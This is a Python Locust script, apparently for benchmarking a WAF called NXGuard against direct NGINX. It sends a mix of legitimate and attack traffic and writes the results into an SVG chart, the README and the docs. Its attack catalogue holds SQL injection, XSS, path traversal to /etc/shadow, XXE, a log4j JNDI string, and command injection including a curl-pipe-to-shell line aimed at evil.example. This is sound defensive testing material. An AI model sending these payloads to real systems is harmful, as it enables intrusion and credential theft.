import html
import json
import os
import random
import re
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any
from urllib.parse import urlencode
from locust import FastHttpUser, between, events, task
from locust.runners import WorkerRunner
from locust.stats import RequestStats, StatsEntry

DIRECT_URL_RAW = os.getenv(
    "NXG_DIRECT_URL",
    "http://localhost:8081/test-perf,http://localhost:8082/test-perf",
)
DIRECT_URLS = [u.strip() for u in DIRECT_URL_RAW.split(",") if u.strip()]
AJP_DIRECT_URL_RAW = os.getenv(
    "NXG_AJP_DIRECT_URL",
    "http://localhost:8089/test-ajp/",
)
AJP_DIRECT_URLS = [u.strip() for u in AJP_DIRECT_URL_RAW.split(",") if u.strip()]

_RAW_GATEWAY = (
    os.getenv("NXG_GATEWAY_BASE")
    or os.getenv("NXG_GATEWAY_URL")
    or os.getenv("NXG_ATTACK_URL")
    or "http://localhost"
).strip().rstrip("/")
for _suffix in ("/test-perf", "/test-ajp", "/test-fastcgi"):
    if _RAW_GATEWAY.endswith(_suffix):
        _RAW_GATEWAY = _RAW_GATEWAY[: -len(_suffix)]
        break
GATEWAY_BASE = _RAW_GATEWAY

ALL_TARGET_PROFILES = {
    "test-perf": ("/test-perf", DIRECT_URLS, f"{GATEWAY_BASE}/test-perf"),
    "test-ajp": ("/test-ajp/", AJP_DIRECT_URLS, f"{GATEWAY_BASE}/test-ajp/"),
    "test-fastcgi": ("/test-fastcgi/", [], f"{GATEWAY_BASE}/test-fastcgi/"),
}
_ENABLED_PROFILES = [
    p.strip()
    for p in os.getenv("NXG_TARGET_PROFILES", "test-perf,test-ajp,test-fastcgi").split(",")
    if p.strip() in ALL_TARGET_PROFILES
]
ACTIVE_PROFILES = [ALL_TARGET_PROFILES[p] for p in _ENABLED_PROFILES] or list(
    ALL_TARGET_PROFILES.values()
)

try:
    ATTACK_RATIO = max(0.0, min(1.0, float(os.getenv("NXG_ATTACK_RATIO", "0.30"))))
except ValueError:
    ATTACK_RATIO = 0.30

BLOCK_CODES = {
    int(code.strip())
    for code in os.getenv("NXG_BLOCK_CODES", "403").split(",")
    if code.strip().isdigit()
} or {403}

WAIT_MIN = float(os.getenv("NXG_WAIT_MIN", "0.10"))
WAIT_MAX = float(os.getenv("NXG_WAIT_MAX", "0.30"))
IP_POOL_SIZE = int(os.getenv("NXG_IP_POOL_SIZE", "200"))
GOTESTWAF_DIR = os.getenv("NXG_GOTESTWAF_DIR", "").strip()
UPDATE_DOCS = os.getenv("NXG_UPDATE_DOCS", "1").strip().lower() not in (
    "0",
    "false",
    "no",
)

REPO_ROOT = Path(__file__).resolve().parent.parent
COMPOSE_PATH = REPO_ROOT / "docker-compose.yml"
ATTACK_SVG_PATH = REPO_ROOT / ".github/pages/docs/public/assets/locust_attack_benchmark.svg"
README_PATH = REPO_ROOT / "README.md"
PAGES_EN_PATH = REPO_ROOT / ".github/pages/docs/guide/benchmarks.md"
PAGES_PT_PATH = REPO_ROOT / ".github/pages/docs/pt/guide/benchmarks.md"

_COUNTER_KEYS = (
    "direct_attack_total",
    "direct_attack_blocked",
    "nxguard_attack_total",
    "nxguard_attack_blocked",
    "direct_legit_total",
    "direct_legit_ok",
    "direct_legit_blocked",
    "nxguard_legit_total",
    "nxguard_legit_ok",
    "nxguard_legit_blocked",
)
_COUNTERS: dict[str, int] = {k: 0 for k in _COUNTER_KEYS}


def _reset_counters() -> None:
    for key in _COUNTER_KEYS:
        _COUNTERS[key] = 0


@events.reset_stats.add_listener
def _on_reset_stats(**kwargs) -> None:
    _reset_counters()


@events.report_to_master.add_listener
def _on_report_to_master(client_id: str, data: dict[str, Any], **kwargs) -> None:
    data["nxg_attack_counters"] = dict(_COUNTERS)
    _reset_counters()


@events.worker_report.add_listener
def _on_worker_report(client_id: str, data: dict[str, Any], **kwargs) -> None:
    worker_counters = data.get("nxg_attack_counters") or {}
    for key in _COUNTER_KEYS:
        _COUNTERS[key] += int(worker_counters.get(key, 0) or 0)


@dataclass(frozen=True)
class AttackVector:
    category: str
    method: str = "GET"
    path_suffix: str = ""
    query: dict[str, str] = field(default_factory=dict)
    headers: dict[str, str] = field(default_factory=dict)
    body: str | None = None
    content_type: str | None = None


def _build_ip_pool(size: int) -> list[str]:
    if size <= 0:
        return []
    return [
        f"10.{(i // 64516) % 255}.{(i // 254) % 254}.{(i % 254) + 1}"
        for i in range(size)
    ]


def _unquote_yaml_scalar(raw: str) -> str:
    text = raw.strip()
    if len(text) >= 2 and text[0] == "'" and text[-1] == "'":
        return text[1:-1].replace("''", "'")
    if len(text) >= 2 and text[0] == '"' and text[-1] == '"':
        inner = text[1:-1]
        return bytes(inner, "utf-8").decode("unicode_escape")
    return text


def _load_gotestwaf_payloads(directory: str) -> list[AttackVector]:
    """Extracts GoTestWAF YAML payload list items using stdlib parsing."""
    if not directory:
        return []
    root = Path(directory)
    if not root.is_dir():
        return []

    vectors: list[AttackVector] = []
    for path in sorted(root.rglob("*.y*ml")):
        if not path.is_file():
            continue
        in_payload_block = False
        payload_indent = -1
        for raw_line in path.read_text(encoding="utf-8", errors="ignore").splitlines():
            stripped = raw_line.strip()
            if not stripped or stripped.startswith("#"):
                continue
            indent = len(raw_line) - len(raw_line.lstrip(" "))
            if re.match(r"^payload\s*:\s*$", stripped):
                in_payload_block = True
                payload_indent = indent
                continue
            if in_payload_block:
                if indent <= payload_indent and not stripped.startswith("- "):
                    in_payload_block = False
                    continue
                if stripped.startswith("- "):
                    val = _unquote_yaml_scalar(stripped[2:])
                    if val:
                        vectors.append(
                            AttackVector(
                                category="gotestwaf",
                                method="GET",
                                query={"q": val},
                            )
                        )
    return vectors


LEGIT_USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
]

LEGIT_TEMPLATES: list[dict[str, Any]] = [
    {"method": "GET", "query": {"page": "1", "limit": "20", "sort": "asc"}},
    {"method": "GET", "query": {"q": "status", "env": "prod"}},
    {"method": "GET", "query": {"region": "us-east-1", "format": "json"}},
    {
        "method": "POST",
        "json": {"event": "healthcheck", "service": "web-api", "latency_ms": 12},
    },
    {
        "method": "POST",
        "json": {"action": "metrics", "count": 5, "ok": True},
    },
]

BUILTIN_ATTACKS: list[AttackVector] = [
    # SQL Injection (OWASP CRS 942)
    AttackVector(category="sqli", method="GET", query={"id": "1' OR '1'='1' --"}),
    AttackVector(category="sqli", method="GET", query={"q": "1 UNION SELECT username,password FROM users--"}),
    AttackVector(
        category="sqli",
        method="POST",
        content_type="application/json",
        body=json.dumps({"username": "admin' OR 1=1#", "password": "x"}),
    ),
    AttackVector(category="sqli", method="GET", query={"filter": "1; DROP TABLE users;--"}),

    # Cross-Site Scripting (OWASP CRS 941)
    AttackVector(category="xss", method="GET", query={"q": "<script>alert(document.cookie)</script>"}),
    AttackVector(category="xss", method="GET", query={"name": "\"><img src=x onerror=alert(1)>"}),
    AttackVector(
        category="xss",
        method="POST",
        content_type="application/x-www-form-urlencoded",
        body="comment=%3Csvg%2Fonload%3Dalert(1)%3E",
    ),

    # Remote Code Execution / Command Injection (OWASP CRS 932)
    AttackVector(category="rce", method="GET", query={"cmd": "; cat /etc/passwd"}),
    AttackVector(category="rce", method="GET", query={"host": "127.0.0.1 && /bin/bash -i"}),
    AttackVector(
        category="rce",
        method="POST",
        content_type="application/json",
        body=json.dumps({"exec": "$(curl http://evil.example/shell.sh | sh)"}),
    ),

    # Local File Inclusion / Path Traversal (OWASP CRS 930)
    AttackVector(category="lfi", method="GET", query={"file": "../../../../etc/passwd"}),
    AttackVector(category="lfi", method="GET", query={"path": "../../../../etc/shadow"}),
    AttackVector(category="lfi", method="GET", query={"template": "/proc/self/environ"}),

    # Remote File Inclusion (OWASP CRS 931)
    AttackVector(category="rfi", method="GET", query={"include": "http://169.254.169.254/latest/meta-data/"}),
    AttackVector(category="rfi", method="GET", query={"page": "https://evil.example/payload.txt?"}),

    # Generic Injection / SSTI / XXE (OWASP CRS 934 / 921)
    AttackVector(category="injection", method="GET", query={"expr": "${jndi:ldap://evil.example/a}"}),
    AttackVector(category="injection", method="GET", query={"tpl": "{{7*7}}[[5*5]]"}),
    AttackVector(
        category="injection",
        method="POST",
        content_type="application/xml",
        body='<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><r>&e;</r>',
    ),

    # Scanner / Bad Bot Detection (OWASP CRS 913)
    AttackVector(category="scanner", method="GET", headers={"User-Agent": "sqlmap/1.7.8#stable (https://sqlmap.org)"}),
    AttackVector(category="scanner", method="GET", headers={"User-Agent": "Nikto/2.1.6"}),
    AttackVector(category="scanner", method="GET", path_suffix="/.env"),
]


IP_POOL = _build_ip_pool(IP_POOL_SIZE)
GOTESTWAF_VECTORS = _load_gotestwaf_payloads(GOTESTWAF_DIR)
ATTACK_CATALOG = BUILTIN_ATTACKS + GOTESTWAF_VECTORS


class AttackSimulationUser(FastHttpUser):
    """Compares direct NGINX vs NXGuard latency and block counts under mixed attack load."""

    host = GATEWAY_BASE
    wait_time = between(WAIT_MIN, WAIT_MAX)

    def _base_headers(self, user_agent: str | None = None) -> dict[str, str]:
        headers = {"User-Agent": user_agent or random.choice(LEGIT_USER_AGENTS)}
        if IP_POOL:
            headers["X-Forwarded-For"] = random.choice(IP_POOL)
        return headers

    @staticmethod
    def _build_url(base_url: str, path_suffix: str = "", query: dict[str, str] | None = None) -> str:
        url = f"{base_url.rstrip('/')}{path_suffix}" if path_suffix else base_url
        if query:
            sep = "&" if "?" in url else "?"
            url = f"{url}{sep}{urlencode(query)}"
        return url

    @task
    def send_mixed_traffic(self) -> None:
        is_attack = random.random() < ATTACK_RATIO
        if is_attack:
            vector = random.choice(ATTACK_CATALOG)
            method = vector.method
            path_suffix = vector.path_suffix
            query = vector.query
            body = vector.body
            headers = self._base_headers(vector.headers.get("User-Agent"))
            for k, v in vector.headers.items():
                headers[k] = v
            if vector.content_type:
                headers["Content-Type"] = vector.content_type
        else:
            tpl = random.choice(LEGIT_TEMPLATES)
            method = tpl["method"]
            path_suffix = ""
            query = tpl.get("query")
            headers = self._base_headers()
            body = None
            if "json" in tpl:
                headers["Content-Type"] = "application/json"
                body = json.dumps(tpl["json"])

        route_label, direct_urls, nxguard_url = random.choice(ACTIVE_PROFILES)
        targets = [("nxguard", nxguard_url)]
        if direct_urls:
            targets.append(("direct", random.choice(direct_urls)))
        random.shuffle(targets)

        for side, base_url in targets:
            url = self._build_url(base_url, path_suffix=path_suffix, query=query)
            with self.client.request(
                method,
                url,
                name=f"{side}:{route_label}",
                headers=headers,
                data=body,
                catch_response=True,
            ) as resp:
                status = resp.status_code
                if is_attack:
                    _COUNTERS[f"{side}_attack_total"] += 1
                    if status in BLOCK_CODES:
                        _COUNTERS[f"{side}_attack_blocked"] += 1
                        resp.success()
                    elif status < 400 or (side == "direct" and status == 404):
                        resp.success()
                    else:
                        resp.failure(f"HTTP {status}")
                else:
                    _COUNTERS[f"{side}_legit_total"] += 1
                    if status in BLOCK_CODES:
                        _COUNTERS[f"{side}_legit_blocked"] += 1
                        resp.failure(f"False positive (HTTP {status})")
                    elif status == 429:
                        resp.failure("Rate limited (HTTP 429)")
                    elif status >= 400:
                        resp.failure(f"HTTP {status}")
                    else:
                        _COUNTERS[f"{side}_legit_ok"] += 1
                        resp.success()


def _combine_entries(stats: RequestStats, entries: list[StatsEntry], name: str) -> StatsEntry | None:
    active = [e for e in entries if e.num_requests > 0]
    if not active:
        return None
    combined = StatsEntry(stats, name, "ALL", use_response_times_cache=False)
    for entry in active:
        combined.extend(entry)
    return combined


def _resolve_user_count(environment: Any) -> int:
    parsed = getattr(environment, "parsed_options", None)
    num_users = getattr(parsed, "num_users", None) if parsed else None
    if isinstance(num_users, int) and num_users > 0:
        return num_users
    runner = getattr(environment, "runner", None)
    target = getattr(runner, "target_user_count", None) if runner else None
    if isinstance(target, int) and target > 0:
        return target
    user_count = getattr(runner, "user_count", 0) if runner else 0
    return int(user_count or 0)


def _format_duration(environment: Any, stats_entries: list[StatsEntry]) -> str:
    parsed = getattr(environment, "parsed_options", None)
    run_time = getattr(parsed, "run_time", None) if parsed else None
    if isinstance(run_time, str) and run_time.strip():
        return run_time.strip()
    if isinstance(run_time, (int, float)) and run_time > 0:
        secs = int(round(run_time))
    else:
        starts = [getattr(e, "start_time", 0) or 0 for e in stats_entries if getattr(e, "start_time", 0)]
        ends = [getattr(e, "last_request_timestamp", 0) or 0 for e in stats_entries]
        start_ts = min(starts) if starts else 0
        end_ts = max(ends) if ends else 0
        secs = max(1, int(round(end_ts - start_ts))) if end_ts > start_ts else 0

    if secs >= 60 and secs % 60 == 0:
        return f"{secs // 60}m"
    return f"{secs}s" if secs > 0 else "custom"


def _extract_service_block(content: str, service_name: str) -> str:
    match = re.search(
        rf"(?m)^  {re.escape(service_name)}:\s*\n(.*?)(?=^  \S|\Z)",
        content,
        re.DOTALL,
    )
    return match.group(1) if match else ""


def _detect_compose_topology(compose_path: Path = COMPOSE_PATH) -> dict[str, str]:
    topo = {
        "workers": os.getenv("NXG_BENCH_WORKERS", "").strip(),
        "memory": os.getenv("NXG_BENCH_MEMORY", "").strip(),
        "cpuset": "",
        "backend_image": "nginx:alpine",
        "backend_replicas": "2",
        "backend_memory": "64M",
        "ipxa_memory": "512M",
    }
    if compose_path.exists():
        content = compose_path.read_text(encoding="utf-8")
        main_block = _extract_service_block(content, "main")
        if main_block:
            if not topo["workers"]:
                m = re.search(r"NGINX_WORKER_PROCESSES\s*=\s*([^\s#]+)", main_block)
                topo["workers"] = m.group(1) if m else "4"
            if not topo["memory"]:
                m = re.search(r"(?m)^\s*memory:\s*([^\s#]+)", main_block)
                topo["memory"] = m.group(1) if m else "1536M"
            m_cpu = re.search(r'(?m)^\s*cpuset:\s*["\']?([^"\'\s#]+)["\']?', main_block)
            if m_cpu:
                topo["cpuset"] = m_cpu.group(1)

        backend_block = _extract_service_block(content, "test-perf")
        if backend_block:
            m_img = re.search(r'(?m)^\s*image:\s*["\']?([^"\'\s#]+)["\']?', backend_block)
            if m_img:
                topo["backend_image"] = m_img.group(1)
            m_rep = re.search(r"(?m)^\s*replicas:\s*([0-9]+)", backend_block)
            if m_rep:
                topo["backend_replicas"] = m_rep.group(1)
            m_mem = re.search(r"(?m)^\s*memory:\s*([^\s#]+)", backend_block)
            if m_mem:
                topo["backend_memory"] = m_mem.group(1)

        ipxa_block = _extract_service_block(content, "ipxa")
        if ipxa_block:
            m_ipxa = re.search(r"(?m)^\s*memory:\s*([^\s#]+)", ipxa_block)
            if m_ipxa:
                topo["ipxa_memory"] = m_ipxa.group(1)

    topo["workers"] = topo["workers"] or "4"
    topo["memory"] = topo["memory"] or "1536M"
    return topo


def _detect_compose_resources(compose_path: Path = COMPOSE_PATH) -> tuple[str, str]:
    topo = _detect_compose_topology(compose_path)
    return topo["workers"], topo["memory"]


def _bar_width(value: float, scale_max: float) -> int:
    if value <= 0 or scale_max <= 0:
        return 4
    return max(4, min(480, int(round((value / scale_max) * 480.0))))


def _render_attack_svg(summary: dict[str, Any]) -> str:
    scale_max = max(summary["nxg_p95"], summary["direct_p95"], 1.0) * 1.15
    d_min_w = _bar_width(summary["direct_min"], scale_max)
    n_min_w = _bar_width(summary["nxg_min"], scale_max)
    d_p50_w = _bar_width(summary["direct_p50"], scale_max)
    n_p50_w = _bar_width(summary["nxg_p50"], scale_max)
    d_p95_w = _bar_width(summary["direct_p95"], scale_max)
    n_p95_w = _bar_width(summary["nxg_p95"], scale_max)
    d_blk_w = _bar_width(summary["direct_block_pct"], 100.0)
    n_blk_w = _bar_width(summary["nxg_block_pct"], 100.0)

    esc = html.escape
    workers = esc(str(summary["workers"]))
    memory = esc(str(summary["memory"]))
    duration = esc(str(summary["duration"]))

    return f"""<svg xmlns="http://www.w3.org/2000/svg" width="840" height="475" viewBox="0 0 840 475" role="img" aria-label="NXGuard Attack Load Simulation — Direct NGINX vs NXGuard">
  <defs>
    <style>
      .bg {{ fill: #ffffff; stroke: #e2e8f0; stroke-width: 1.5; }}
      .title {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 17px; font-weight: 700; fill: #0f172a; }}
      .subtitle {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 12px; fill: #64748b; }}
      .card {{ fill: #f8fafc; stroke: #e2e8f0; stroke-width: 1; }}
      .card-label {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 11px; font-weight: 600; fill: #64748b; }}
      .card-value {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 18px; font-weight: 700; fill: #0f172a; }}
      .card-sub {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 10.5px; fill: #64748b; }}
      .group-title {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 11px; font-weight: 700; fill: #475569; text-transform: uppercase; letter-spacing: 0.4px; }}
      .row-label {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 13px; font-weight: 700; fill: #0f172a; }}
      .track {{ fill: #f1f5f9; }}
      .bar-direct {{ fill: #94a3b8; }}
      .bar-nxg-blk {{ fill: #10b981; }}
      .bar-nxg-min {{ fill: #0ea5e9; }}
      .bar-nxg-p50 {{ fill: #3b82f6; }}
      .bar-nxg-p95 {{ fill: #8b5cf6; }}
      .val-text {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 12.5px; font-weight: 700; fill: #0f172a; }}
      .note-text {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 11.5px; fill: #64748b; }}
      .legend-text {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 11px; fill: #475569; }}
      .footer {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; font-size: 10.5px; fill: #94a3b8; }}
    </style>
  </defs>

  <rect x="1" y="1" width="838" height="473" rx="12" class="bg"/>

  <!-- Header -->
  <text x="24" y="34" class="title">NXGuard Attack Load Simulation — Direct NGINX vs NXGuard</text>
  <text x="24" y="54" class="subtitle">{summary["users"]} concurrent clients · {summary["total_reqs"]:,} total requests ({summary["direct_reqs"]:,} direct / {summary["nxg_reqs"]:,} proxied) · {duration}</text>

  <!-- 4 KPI Cards -->
  <rect x="24" y="72" width="186" height="68" rx="8" class="card"/>
  <rect x="24" y="72" width="4" height="68" rx="2" fill="#2563eb"/>
  <text x="38" y="92" class="card-label">Throughput</text>
  <text x="38" y="115" class="card-value">{summary["nxg_rps"]:.2f} req/s</text>
  <text x="38" y="131" class="card-sub">Aggregated: {summary["agg_rps"]:.2f} req/s</text>

  <rect x="224" y="72" width="186" height="68" rx="8" class="card"/>
  <rect x="224" y="72" width="4" height="68" rx="2" fill="#0ea5e9"/>
  <text x="238" y="92" class="card-label">Latency Overhead</text>
  <text x="238" y="115" class="card-value">{summary["p50_diff"]:+.2f} ms p50</text>
  <text x="238" y="131" class="card-sub">Avg extra: {summary["avg_diff"]:+.2f} ms</text>

  <rect x="424" y="72" width="186" height="68" rx="8" class="card"/>
  <rect x="424" y="72" width="4" height="68" rx="2" fill="#10b981"/>
  <text x="438" y="92" class="card-label">Attacks Blocked</text>
  <text x="438" y="115" class="card-value">{summary["nxg_attack_blocked"]:,} ({summary["nxg_block_pct"]:.1f}%)</text>
  <text x="438" y="131" class="card-sub">Direct: {summary["direct_attack_blocked"]:,} ({summary["direct_block_pct"]:.1f}%)</text>

  <rect x="624" y="72" width="192" height="68" rx="8" class="card"/>
  <rect x="624" y="72" width="4" height="68" rx="2" fill="#8b5cf6"/>
  <text x="638" y="92" class="card-label">Legit Pass Rate</text>
  <text x="638" y="115" class="card-value">{summary["nxg_legit_pass_pct"]:.2f}%</text>
  <text x="638" y="131" class="card-sub">Direct: {summary["direct_legit_pass_pct"]:.2f}%</text>

  <!-- Legend -->
  <rect x="24" y="158" width="10" height="10" rx="2" class="bar-direct"/>
  <text x="39" y="167" class="legend-text">Direct NGINX (:8081-8082)</text>
  <rect x="206" y="158" width="10" height="10" rx="2" fill="#2563eb"/>
  <text x="221" y="167" class="legend-text">Through NXGuard (:8080)</text>

  <!-- Section 1: Security Gain -->
  <text x="24" y="192" class="group-title">Security Gain (higher is better)</text>
  <text x="24" y="222" class="row-label">Blocked</text>
  <rect x="108" y="204" width="480" height="12" rx="6" class="track"/>
  <rect x="108" y="204" width="{d_blk_w}" height="12" rx="6" class="bar-direct"/>
  <rect x="108" y="220" width="480" height="14" rx="7" class="track"/>
  <rect x="108" y="220" width="{n_blk_w}" height="14" rx="7" class="bar-nxg-blk"/>
  <text x="604" y="222" class="val-text">{summary["nxg_block_pct"]:.1f}%</text>
  <text x="668" y="222" class="note-text">{summary["nxg_attack_blocked"]:,}/{summary["nxg_attack_total"]:,} vs Direct {summary["direct_attack_blocked"]:,}/{summary["direct_attack_total"]:,}</text>

  <!-- Section 2: Latency Cost -->
  <text x="24" y="260" class="group-title">Latency Cost (lower is better)</text>
  <text x="24" y="292" class="row-label">Min</text>
  <rect x="108" y="274" width="480" height="12" rx="6" class="track"/>
  <rect x="108" y="274" width="{d_min_w}" height="12" rx="6" class="bar-direct"/>
  <rect x="108" y="290" width="480" height="14" rx="7" class="track"/>
  <rect x="108" y="290" width="{n_min_w}" height="14" rx="7" class="bar-nxg-min"/>
  <text x="604" y="292" class="val-text">{summary["nxg_min"]:.2f} ms</text>
  <text x="676" y="292" class="note-text">Direct {summary["direct_min"]:.2f} ms ({summary["min_diff"]:+.2f} ms)</text>

  <text x="24" y="346" class="row-label">p50</text>
  <rect x="108" y="328" width="480" height="12" rx="6" class="track"/>
  <rect x="108" y="328" width="{d_p50_w}" height="12" rx="6" class="bar-direct"/>
  <rect x="108" y="344" width="480" height="14" rx="7" class="track"/>
  <rect x="108" y="344" width="{n_p50_w}" height="14" rx="7" class="bar-nxg-p50"/>
  <text x="604" y="346" class="val-text">{summary["nxg_p50"]:.2f} ms</text>
  <text x="676" y="346" class="note-text">Direct {summary["direct_p50"]:.2f} ms ({summary["p50_diff"]:+.2f} ms)</text>

  <text x="24" y="400" class="row-label">p95</text>
  <rect x="108" y="382" width="480" height="12" rx="6" class="track"/>
  <rect x="108" y="382" width="{d_p95_w}" height="12" rx="6" class="bar-direct"/>
  <rect x="108" y="398" width="480" height="14" rx="7" class="track"/>
  <rect x="108" y="398" width="{n_p95_w}" height="14" rx="7" class="bar-nxg-p95"/>
  <text x="604" y="400" class="val-text">{summary["nxg_p95"]:.2f} ms</text>
  <text x="676" y="400" class="note-text">Direct {summary["direct_p95"]:.2f} ms ({summary["p95_diff"]:+.2f} ms)</text>

  <!-- Footer -->
  <text x="816" y="455" text-anchor="end" class="footer">Generated from Locust attack simulation (tests/locust_attack.py) · {workers} NGINX workers · {memory} RAM limit</text>
</svg>
"""


def _update_readme(summary: dict[str, Any], readme_path: Path = README_PATH) -> bool:
    if not readme_path.exists():
        return False

    content = readme_path.read_text(encoding="utf-8")
    cpu_note = f", `cpuset {summary['cpuset']}`" if summary.get("cpuset") else ""
    net_blocked = summary["nxg_attack_blocked"] - summary["direct_attack_blocked"]
    legit_impact = (
        "Zero disruption"
        if summary["nxg_legit_pass_pct"] >= 99.99
        else f"{summary['nxg_legit_total'] - summary['nxg_legit_ok']:,} errors"
    )
    new_section = (
        "### Attack Load Simulation & Latency Overhead\n"
        f"Tested with **{summary['users']} simultaneous users** over {summary['duration']} on "
        f"**{summary['workers']} NGINX workers** (`{summary['memory']}` RAM limit, "
        f"`tests/locust_attack.py`, {summary['total_reqs']:,} total requests) comparing direct NGINX against NXGuard:\n\n"
        "| Metric | Direct NGINX (No WAF) | Through NXGuard | Net Impact |\n"
        "|---|---|---|---|\n"
        f"| **Attacks Blocked** | `{summary['direct_attack_blocked']:,} / {summary['direct_attack_total']:,}` (`{summary['direct_block_pct']:.1f}%`) | "
        f"`{summary['nxg_attack_blocked']:,} / {summary['nxg_attack_total']:,}` (`{summary['nxg_block_pct']:.1f}%`) | **+{net_blocked:,} threats blocked** |\n"
        f"| **Legitimate Traffic** | `{summary['direct_legit_pass_pct']:.2f}%` | "
        f"`{summary['nxg_legit_pass_pct']:.2f}%` (`{summary['nxg_legit_ok']:,} / {summary['nxg_legit_total']:,}`) | **{legit_impact}** |\n"
        f"| **Median Latency (`p50`)** | `{summary['direct_p50']:.2f} ms` | `{summary['nxg_p50']:.2f} ms` | **`{summary['p50_diff']:+.2f} ms` WAF overhead** |\n"
        f"| **Throughput** | `{summary['direct_rps']:.2f} req/s` | `{summary['nxg_rps']:.2f} req/s` | **`{summary['agg_rps']:.2f} req/s` aggregated** |\n\n"
        "![NXGuard Attack Load Simulation](.github/pages/docs/public/assets/locust_attack_benchmark.svg)\n\n"
        f"* **Test Setup (`docker-compose.yml`):** NXGuard `main` (`{summary['workers']} NGINX workers`{cpu_note}, "
        f"`{summary['memory']}` RAM) compared against direct `test-perf` (`{summary['backend_image']}`, "
        f"`{summary['backend_replicas']}` replicas, `{summary['backend_memory']}` RAM each) under mixed "
        f"`{summary['attack_ratio']:.0%}` attack + legitimate traffic with `{summary['ip_pool_size']}` simulated client IPs "
        f"(`X-Forwarded-For`) and `ipxa` (`{summary['ipxa_memory']}` RAM) active (`Min` `{summary['nxg_min']:.2f} ms`, "
        f"`Avg` `{summary['nxg_avg']:.2f} ms`, `p95` `{summary['nxg_p95']:.2f} ms`)."
    )

    existing_pattern = re.compile(
        r"### Attack Load Simulation[^\n]*\n.*?(?=\n\n---)",
        re.DOTALL,
    )
    updated, count = existing_pattern.subn(new_section, content, count=1)
    if count == 0:
        anchor_pattern = re.compile(
            r"(!\[WAF Evaluation Report\]\(\.github/pages/docs/public/assets/benchmarks\.png\))",
            re.DOTALL,
        )
        updated, count = anchor_pattern.subn(rf"\1\n\n{new_section}", content, count=1)
    if count == 0:
        return False

    readme_path.write_text(updated, encoding="utf-8")
    return True


def _update_pages_docs(
    summary: dict[str, Any],
    en_path: Path = PAGES_EN_PATH,
    pt_path: Path = PAGES_PT_PATH,
) -> list[Path]:
    p50 = f"{summary['p50_diff']:+.1f} ms p50"
    rps = f"{summary['nxg_rps']:.0f} req/s"
    blocked = (
        f"`{summary['nxg_block_pct']:.1f}%` (`{summary['nxg_attack_blocked']:,}` requests) "
        f"vs `{summary['direct_block_pct']:.1f}%` (`{summary['direct_attack_blocked']:,}`) direct"
    )
    blocked_pt = (
        f"`{summary['nxg_block_pct']:.1f}%` (`{summary['nxg_attack_blocked']:,}` requisições) "
        f"vs `{summary['direct_block_pct']:.1f}%` (`{summary['direct_attack_blocked']:,}`) direto"
    )
    sizing = f"`{summary['workers']}` workers · `{summary['memory']}` memory"
    sizing_pt = f"`{summary['workers']}` workers · `{summary['memory']}` de memória"
    targets = [
        (
            en_path,
            (
                (r"^\| \*\*Throughput\*\* \|.*$", f"| **Throughput** | `{rps}` (`{summary['users']}` concurrent users) |"),
                (r"^\| \*\*Gateway Sizing\*\* \|.*$", f"| **Gateway Sizing** | {sizing} |"),
                (r"^\| \*\*Blocked Attack Traffic\*\* \|.*$", f"| **Blocked Attack Traffic** | {blocked} |"),
                (r"^\| \*\*Median Latency Overhead\*\* \|.*$", f"| **Median Latency Overhead** | `{p50}` |"),
            ),
        ),
        (
            pt_path,
            (
                (r"^\| \*\*Vazão\*\* \|.*$", f"| **Vazão** | `{rps}` (`{summary['users']}` usuários simultâneos) |"),
                (r"^\| \*\*Dimensionamento do Gateway\*\* \|.*$", f"| **Dimensionamento do Gateway** | {sizing_pt} |"),
                (r"^\| \*\*Tráfego de Ataque Bloqueado\*\* \|.*$", f"| **Tráfego de Ataque Bloqueado** | {blocked_pt} |"),
                (r"^\| \*\*Overhead de Latência Mediana\*\* \|.*$", f"| **Overhead de Latência Mediana** | `{p50}` |"),
            ),
        ),
    ]
    updated_files: list[Path] = []
    for path, rows in targets:
        if not path.exists():
            continue
        with path.open(encoding="utf-8", newline="") as handle:
            raw = handle.read()
        eol = "\r\n" if "\r\n" in raw else "\n"
        content = raw.replace("\r\n", "\n")
        updated = re.sub(
            r"\(\d+ req/s, [+-][\d.]+ ms p50\)", f"({rps}, {p50})", content, count=1
        )
        for pattern, replacement in rows:
            updated = re.sub(pattern, lambda _m, r=replacement: r, updated, count=1, flags=re.MULTILINE)
        if updated != content:
            with path.open("w", encoding="utf-8", newline="") as handle:
                handle.write(updated.replace("\n", eol))
            updated_files.append(path)
    return updated_files


def _update_attack_artifacts(summary: dict[str, Any]) -> list[str]:
    updated: list[str] = []
    if ATTACK_SVG_PATH.parent.exists():
        ATTACK_SVG_PATH.write_text(_render_attack_svg(summary), encoding="utf-8")
        updated.append(str(ATTACK_SVG_PATH.relative_to(REPO_ROOT)))
    if _update_readme(summary, README_PATH):
        updated.append(str(README_PATH.relative_to(REPO_ROOT)))
    for path in _update_pages_docs(summary, PAGES_EN_PATH, PAGES_PT_PATH):
        updated.append(str(path.relative_to(REPO_ROOT)))
    return updated


@events.quitting.add_listener
def print_attack_summary(environment, **kwargs) -> None:
    """Prints Direct vs NXGuard latency overhead and attack block comparison."""
    if isinstance(environment.runner, WorkerRunner):
        return

    all_entries = list(environment.stats.entries.values())
